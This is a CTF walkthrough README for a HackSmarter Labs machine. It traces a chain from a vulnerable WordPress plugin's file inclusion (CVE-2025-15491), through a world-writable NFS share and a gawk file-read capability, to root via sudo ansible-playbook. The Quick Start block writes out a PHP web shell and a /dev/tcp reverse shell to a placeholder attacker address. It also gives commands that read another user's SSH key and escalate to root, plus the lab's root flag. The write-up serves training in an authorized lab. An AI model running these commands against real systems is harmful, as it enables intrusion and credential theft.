<div align="center">

<img src="assets/wordplay-hero.png" alt="Wordplay — HackSmarter Labs Linux CTF walkthrough" width="920"/>

# Wordplay — HackSmarter Labs Walkthrough

**Linux CTF Assessment** · **WordPress · Post Slides LFI · NFS · Linux Capabilities · Ansible**

[![Platform](https://img.shields.io/badge/PLATFORM-HackSmarter%20Labs-7c3aed?style=for-the-badge)](https://www.hacksmarter.org/)
[![Category](https://img.shields.io/badge/CATEGORY-Linux%20%C2%B7%20WordPress%20%C2%B7%20NFS-0ea5e9?style=for-the-badge)](#)
[![Status](https://img.shields.io/badge/STATUS-ROOTED-22c55e?style=for-the-badge)](#)
[![Author](https://img.shields.io/badge/AUTHOR-Sharat%20S%20Unnithan-111827?style=for-the-badge&logo=github)](https://github.com/SHARAT-S-UNNITHAN)

**Target:** `10.0.18.156` · `lklinux1.local`  
**Date:** 2026-12-22 UTC  
**Author:** [Sharat S Unnithan](https://github.com/SHARAT-S-UNNITHAN)

[📖 Full Walkthrough](Guide.md) · [✅ Answers](answers.txt) · [🗂 Evidence](evidence/) · [📝 Raw Notes](Wordplay_Walkthrough.txt)

</div>

---

## 🏆 Answers at a Glance

| Question | Answer | Where it came from |
| :--- | :--- | :--- |
| **What is the root flag?** | `507e9603008398a10fbf4474dd769d5a` | `/root/root.txt` read as root through the passwordless `sudo /usr/bin/ansible-playbook` entry on `lklinux1.local` (10.0.18.156). The localhost playbook runs `cat /root/root.txt` and prints `flag.stdout_lines`. |

> **Public-release note:** The required root flag is published above as the lab deliverable. Martin's SSH private key, WordPress session cookies, live reverse-shell details (attacker VPN IP), raw shell files and private engagement artifacts are redacted and remain outside this repository.

---

## 🗺️ Attack Path

```mermaid
flowchart TD
    A["Nmap 10.0.18.156<br/>22 SSH · 80 HTTP · 111 rpcbind · 2049 NFS"] --> B["WordPress 6.9.4<br/>wpscan users: admin, john"]
    B --> C["Weak credentials<br/>john:john (non-admin)"]
    C --> D["post-slides 1.0.1<br/>LFI CVE-2025-15491 via skin shortcode"]
    D --> E["showmount -e<br/>/var/nfs/documents * (world-writable)"]
    E --> F["Mount NFS + plant shell.php / bash.sh<br/>WP shortcode triggers include"]
    F --> G["Reverse shell as www-data"]
    G --> H["getcap -r /<br/>/usr/bin/gawk cap_dac_read_search=ep"]
    H --> I["gawk getline reads /home/martin/.ssh/id_rsa"]
    I --> J["SSH as martin"]
    J --> K["sudo -l<br/>(root) NOPASSWD: /usr/bin/ansible-playbook"]
    K --> L["Localhost playbook reads /root/root.txt"]
    L --> M["ROOT FLAG<br/>507e9603008398a10fbf4474dd769d5a"]
```

```text
Nmap: 22 SSH · 80 WordPress · 111 rpcbind · 2049 NFS
  ──▶ wpscan users: admin, john; weak creds john:john (non-admin)
  ──▶ post-slides 1.0.1 LFI (CVE-2025-15491) through [post-slides skin="..."]
  ──▶ NFS export /var/nfs/documents * mounted world-writable (drwxrwxrwx)
  ──▶ Plant shell.php + bash.sh on NFS, trigger include via WP shortcode
  ──▶ www-data reverse shell
  ──▶ /usr/bin/gawk cap_dac_read_search=ep → arbitrary file read
  ──▶ Read martin's SSH private key → SSH as martin
  ──▶ sudo -l: (root) NOPASSWD: /usr/bin/ansible-playbook
  ──▶ Localhost Ansible playbook reads /root/root.txt
  ──▶ Root flag: 507e9603008398a10fbf4474dd769d5a
```

---

## 📸 Screenshot Walkthrough

> All screenshots are rendered from the actual lab console transcripts. The required root flag is shown in the final screenshots; Martin's private key, session cookies and the attacker reverse-shell address are redacted. Raw captures and private keys remain outside this repository.

<table>
  <tr>
    <td width="33%" valign="top">
      <img src="assets/screenshots/01-recon-nmap.png" alt="Nmap scan of 10.0.18.156 showing SSH, HTTP, rpcbind and NFS"/>
      <br/><sub><b>01 · Recon</b> — Nmap identifies SSH (22), Apache/WordPress (80), rpcbind (111) and NFS (2049); the host is mapped to `lklinux1.local`.</sub>
    </td>
    <td width="33%" valign="top">
      <img src="assets/screenshots/02-wpscan-users.png" alt="wpscan enumerates WordPress users admin and john"/>
      <br/><sub><b>02 · WordPress users</b> — wpscan enumerates `admin` and `john`; `john` is the weak-credential candidate (username-as-password).</sub>
    </td>
    <td width="33%" valign="top">
      <img src="assets/screenshots/03-wp-login-plugin-lfi.png" alt="john:john logs in and wpscan finds post-slides 1.0.1 LFI CVE-2025-15491"/>
      <br/><sub><b>03 · Login + vulnerable plugin</b> — `john:john` authenticates as a non-admin, and `post-slides 1.0.1` is flagged for LFI (CVE-2025-15491).</sub>
    </td>
  </tr>
  <tr>
    <td width="33%" valign="top">
      <img src="assets/screenshots/04-nfs-share.png" alt="showmount reveals world-writable /var/nfs/documents export and the share is mounted"/>
      <br/><sub><b>04 · NFS share</b> — `showmount -e` reveals `/var/nfs/documents *`; mounting it shows a world-writable `drwxrwxrwx` directory.</sub>
    </td>
    <td width="33%" valign="top">
      <img src="assets/screenshots/05-nfs-shell-upload.png" alt="PHP shell and bash reverse-shell script planted on the NFS share"/>
      <br/><sub><b>05 · NFS shell upload</b> — `shell.php` and `bash.sh` are written to the NFS mount. The attacker address is redacted as `<ATTACKER_IP>`.</sub>
    </td>
    <td width="33%" valign="top">
      <img src="assets/screenshots/06-lfi-shortcode-shell.png" alt="Post Slides shortcode triggers LFI and a www-data reverse shell connects"/>
      <br/><sub><b>06 · LFI → www-data</b> — The `[post-slides skin="../../../../var/nfs/documents/shell"]` shortcode includes the shell and returns a `www-data` reverse shell.</sub>
    </td>
  </tr>
  <tr>
    <td width="33%" valign="top">
      <img src="assets/screenshots/07-capabilities-getcap.png" alt="getcap reveals /usr/bin/gawk with cap_dac_read_search=ep"/>
      <br/><sub><b>07 · Capability enum</b> — `getcap -r /` finds `/usr/bin/gawk cap_dac_read_search=ep`, which bypasses file permission checks for reads.</sub>
    </td>
    <td width="33%" valign="top">
      <img src="assets/screenshots/08-gawk-ssh-key.png" alt="gawk reads martin's SSH private key with contents redacted and SSH succeeds as martin"/>
      <br/><sub><b>08 · gawk → martin</b> — gawk's `getline` reads `/home/martin/.ssh/id_rsa` (key body redacted); the key is used to SSH in as `martin`.</sub>
    </td>
    <td width="33%" valign="top">
      <img src="assets/screenshots/09-sudo-l-ansible.png" alt="sudo -l shows martin may run /usr/bin/ansible-playbook as root with NOPASSWD"/>
      <br/><sub><b>09 · sudo -l</b> — `martin` may run `/usr/bin/ansible-playbook` as root with no password: `(root) NOPASSWD`.</sub>
    </td>
  </tr>
  <tr>
    <td width="33%" valign="top">
      <img src="assets/screenshots/10-ansible-root-flag.png" alt="ansible-playbook run as root prints the root flag in flag.stdout_lines"/>
      <br/><sub><b>10 · Ansible playbook</b> — A localhost playbook running `cat /root/root.txt` as root prints the flag in `flag.stdout_lines`.</sub>
    </td>
    <td width="33%" valign="top">
      <img src="assets/screenshots/11-root-flag.png" alt="Root flag 507e9603008398a10fbf4474dd769d5a captured from /root/root.txt"/>
      <br/><sub><b>11 · Root flag</b> — Final proof: `507e9603008398a10fbf4474dd769d5a` from `/root/root.txt`.</sub>
    </td>
    <td width="33%" valign="top">
      <img src="assets/screenshots/12-cleanup.png" alt="Cleanup verification showing NFS shells removed and scratch files deleted"/>
      <br/><sub><b>12 · Cleanup</b> — NFS shell files and mount removed; local cookies, playbook and captured key deleted; no leftover escalation account.</sub>
    </td>
  </tr>
</table>

---

## 🧭 Key Findings

| Step | Finding | Why it matters |
| :--- | :--- | :--- |
| **Recon** | `22/tcp` OpenSSH, `80/tcp` Apache/WordPress, `111/tcp` rpcbind, `2049/tcp` NFS | NFS exposure gives a write primitive; SSH gives the target user path |
| **WordPress** | `john:john` valid (non-admin) | Low-privilege authenticated access lets us create content using plugin shortcodes |
| **Plugin** | `post-slides 1.0.1` — `[post-slides skin="..."]` LFI (CVE-2025-15491) | Unvalidated `skin` → PHP `include` with `.php` appended |
| **NFS** | `/var/nfs/documents *` mounted `drwxrwxrwx` | World-writable export is reachable from the web root via traversal |
| **Capability** | `/usr/bin/gawk cap_dac_read_search=ep` | Arbitrary file read as `www-data`, bypassing permissions on `/home/martin/.ssh/id_rsa` |
| **Sudo** | `(root) NOPASSWD: /usr/bin/ansible-playbook` | Arbitrary root command execution via a localhost playbook |

---

## 📁 Repository Structure

```text
Wordplay/
├── README.md                     ← overview, answer, attack path, screenshots
├── Guide.md                      ← full step-by-step walkthrough
├── answers.txt                   ← required answer + chain summary
├── Wordplay_Walkthrough.txt      ← plain-text walkthrough notes
├── .gitignore                    ← blocks private keys, shells, raw captures
├── assets/
│   ├── wordplay-hero.png         ← hero banner
│   └── screenshots/
│       ├── 01-recon-nmap.png
│       ├── 02-wpscan-users.png
│       ├── 03-wp-login-plugin-lfi.png
│       ├── 04-nfs-share.png
│       ├── 05-nfs-shell-upload.png
│       ├── 06-lfi-shortcode-shell.png
│       ├── 07-capabilities-getcap.png
│       ├── 08-gawk-ssh-key.png
│       ├── 09-sudo-l-ansible.png
│       ├── 10-ansible-root-flag.png
│       ├── 11-root-flag.png
│       └── 12-cleanup.png
└── evidence/
    ├── recon_nmap_redacted.txt
    ├── wpscan_users_plugin_redacted.txt
    ├── nfs_export_mount_redacted.txt
    ├── lfi_shell_trigger_redacted.txt
    ├── capabilities_gawk_redacted.txt
    ├── ssh_sudo_ansible_redacted.txt
    └── cleanup_verification.txt
```

---

## ⚠️ Private Artifacts Not Included — and Why

> The following are **not** committed to this public repository and remain in private engagement storage:

| Artifact | Why Not Published |
|---|---|
| Martin's SSH private key (`id_rsa`) | Live private key material; would allow SSH access to the host |
| WordPress session cookies/nonces | Session-specific authentication material |
| Attacker VPN/tunnel address and reverse-shell details | Infrastructure-specific and session-specific; redacted as `<ATTACKER_IP>` |
| Uploaded `shell.php` and `bash.sh` | Live reverse-shell components; planted temporarily and removed during cleanup |
| Raw console captures and private keys | Could contain credentials, session data or working key material |
| Full `getcap -r /` / process output beyond relevant lines | Unrelated system detail not needed to explain the technique |

> **Why this is safe for the walkthrough:** Every private artifact is represented by a sanitized evidence transcript, the exact command used, and an explanation of what it demonstrated. A reader can reproduce the technique in an authorized lab without the repository distributing live private keys, session material or reverse-shell payloads.

> **This walkthrough is for authorized lab assessment and defensive learning only.** Do not run these techniques against systems you do not own or have explicit written permission to test.

---

## 🚀 Quick Start — Reproducing in the Lab

```bash
# 1. Hostname resolution
echo "10.0.18.156 lklinux1.local" | sudo tee -a /etc/hosts

# 2. WordPress enumeration and login
wpscan --url http://lklinux1.local --enumerate u
# john:john (non-admin) — enumerate plugins with --enumerate ap

# 3. Mount the world-writable NFS export
sudo mkdir -p /tmp/wordplay-nfs
sudo mount -t nfs 10.0.18.156:/var/nfs/documents /tmp/wordplay-nfs

# 4. Plant PHP shell + reverse shell (replace <ATTACKER_IP>)
echo '<?php system("/bin/bash /var/nfs/documents/bash.sh");?>' > /tmp/wordplay-nfs/shell.php
printf '#!/bin/bash\n/bin/bash -i >& /dev/tcp/<ATTACKER_IP>/443 0>&1\n' > /tmp/wordplay-nfs/bash.sh
chmod +x /tmp/wordplay-nfs/bash.sh

# 5. Create a WP page with shortcode block, then visit it:
#    [post-slides skin="../../../../var/nfs/documents/shell"]
nc -nlvp 443

# 6. Capability abuse as www-data
/usr/sbin/getcap -r / 2>/dev/null
gawk 'BEGIN{while((getline l < "/home/martin/.ssh/id_rsa")>0) print l}' > martin_key
chmod 600 martin_key
ssh martin@10.0.18.156 -i martin_key

# 7. Privilege escalation via ansible-playbook
sudo -l
cat << 'EOF' > /tmp/read_flag.yml
- hosts: localhost
  tasks:
    - name: Read Proof
      ansible.builtin.shell: cat /root/root.txt
      register: flag
    - debug:
        var: flag.stdout_lines
EOF
sudo /usr/bin/ansible-playbook /tmp/read_flag.yml
# → flag.stdout_lines: ["507e9603008398a10fbf4474dd769d5a"]
```

---

## 📚 References

- **Platform:** [HackSmarter Labs](https://www.hacksmarter.org/)
- **Plugin vulnerability:** Post Slides <= 1.0.1 — Local File Inclusion (`CVE-2025-15491`)
- **Linux capabilities:** `cap_dac_read_search` on `/usr/bin/gawk`
- **Privilege escalation:** `sudo /usr/bin/ansible-playbook` (NOPASSWD)
- **Full step-by-step walkthrough:** [Guide.md](Guide.md)
- **Sanitized transcripts:** [evidence/](evidence/)
- **Required answer:** [answers.txt](answers.txt)

---

*Private engagement material is excluded per the "Private Artifacts Not Included — and Why" policy above. Screenshots are sanitized renders of the lab transcripts.*
